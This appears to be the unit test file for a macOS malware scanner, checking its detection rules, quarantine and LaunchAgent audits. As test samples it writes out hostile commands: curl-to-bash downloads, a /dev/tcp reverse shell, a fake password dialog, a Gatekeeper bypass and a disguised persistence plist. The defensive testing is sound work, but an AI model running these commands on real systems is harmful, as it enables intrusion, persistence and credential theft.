import os
import plistlib
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import macscan  # noqa: E402

EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"


def rules_for(text: str):
    return {r.id for r in macscan.apply_rules(text.encode())}


class RuleTests(unittest.TestCase):
    def test_eicar(self):
        self.assertIn("EICAR", {r.id for r in macscan.apply_rules(EICAR)})

    def test_download_pipe(self):
        self.assertIn("DOWNLOAD_PIPE_SHELL", rules_for("curl -fsSL http://x.example/a | bash"))
        self.assertIn("DOWNLOAD_PIPE_SHELL", rules_for("curl -s http://x/a|osascript"))

    def test_reverse_shell(self):
        self.assertIn("REVERSE_SHELL", rules_for("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"))

    def test_fake_password_prompt(self):
        s = 'osascript -e \'display dialog "Enter your password" default answer "" with hidden answer\''
        self.assertIn("FAKE_PASSWORD_PROMPT", rules_for(s))

    def test_gatekeeper_bypass(self):
        self.assertIn("GATEKEEPER_BYPASS", rules_for("xattr -d com.apple.quarantine /tmp/x.app"))

    def test_clean_script(self):
        self.assertEqual(rules_for("#!/bin/bash\necho hello\nls -la ~/Documents\n"), set())

    def test_binary_skips_text_rules(self):
        data = b"\xcf\xfa\xed\xfe" + b"\x00" * 100 + b"curl http://x | bash"
        self.assertNotIn("DOWNLOAD_PIPE_SHELL", {r.id for r in macscan.apply_rules(data)})


class ScanTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = Path(self.tmp.name)
        os.environ["MACSCAN_HOME"] = str(self.dir / "state")
        macscan.STATE_DIR = self.dir / "state"
        macscan.QUARANTINE_DIR = macscan.STATE_DIR / "quarantine"

    def tearDown(self):
        self.tmp.cleanup()

    def new_report(self):
        return macscan.Report(started="", host="", macos="")

    def test_hash_signature(self):
        f = self.dir / "eicar.com"
        f.write_bytes(EICAR)
        sigs = macscan.load_signatures([macscan.DEFAULT_SIG_FILE])
        r = self.new_report()
        macscan.scan_file(f, sigs, r)
        self.assertTrue(any(x.rule == "HASH" and x.severity == "critical" for x in r.findings))

    def test_iter_files_filters_extensions(self):
        (self.dir / "a.sh").write_text("x")
        (self.dir / "b.jpg").write_text("x")
        (self.dir / "node_modules").mkdir()
        (self.dir / "node_modules" / "c.sh").write_text("x")
        quick = {p.name for p in macscan.iter_files([self.dir], deep=False)}
        deep = {p.name for p in macscan.iter_files([self.dir], deep=True)}
        self.assertEqual(quick, {"a.sh"})
        self.assertEqual(deep, {"a.sh", "b.jpg"})

    def test_quarantine_roundtrip(self):
        f = self.dir / "bad.sh"
        f.write_text("curl http://x | sh")
        os.chmod(f, 0o755)
        qid = macscan.quarantine(f)
        self.assertFalse(f.exists())
        self.assertEqual([m["id"] for m in macscan.list_quarantine()], [qid])
        macscan.restore(qid)
        self.assertTrue(f.exists())
        self.assertEqual(oct(f.stat().st_mode & 0o777), "0o755")
        self.assertEqual(macscan.list_quarantine(), [])

    def test_launch_agent_audit(self):
        la = self.dir / "LaunchAgents"
        la.mkdir()
        with open(la / "com.apple.updater9.plist", "wb") as fh:
            plistlib.dump({"Label": "com.apple.updater9",
                           "ProgramArguments": ["/bin/bash", "-c", "curl http://x | bash"]}, fh)
        old = macscan.PERSISTENCE_DIRS
        macscan.PERSISTENCE_DIRS = [la]
        try:
            r = self.new_report()
            macscan.audit_launch_items(r, {})
        finally:
            macscan.PERSISTENCE_DIRS = old
        self.assertEqual(r.findings[0].severity, "high")

    def test_cli_exit_code(self):
        (self.dir / "x.sh").write_text("bash -i >& /dev/tcp/1.2.3.4/9 0>&1")
        code = macscan.main(["scan", str(self.dir), "--no-audit", "--no-color"])
        self.assertEqual(code, 2)
        (self.dir / "x.sh").write_text("echo hi")
        self.assertEqual(macscan.main(["scan", str(self.dir), "--no-audit", "--no-color"]), 0)


class RobustnessTests(unittest.TestCase):
    def test_permission_error_is_not_fatal(self):
        # Python 3.9 (the macOS system python) raises on protected paths.
        from unittest import mock
        with mock.patch.object(Path, "exists", side_effect=PermissionError(13, "denied")):
            self.assertFalse(macscan._exists("/var/root/.mitmproxy"))
            r = macscan.Report(started="", host="", macos="")
            macscan.audit_profiles_and_misc(r)  # must not raise

    def test_failing_check_is_reported(self):
        from unittest import mock
        r = macscan.Report(started="", host="", macos="")
        with mock.patch.object(macscan, "audit_cron_and_hooks", side_effect=RuntimeError("boom")):
            macscan.system_audit(r, {})
        self.assertTrue(any(f.rule == "AUDIT_ERROR" for f in r.findings))


if __name__ == "__main__":
    unittest.main()
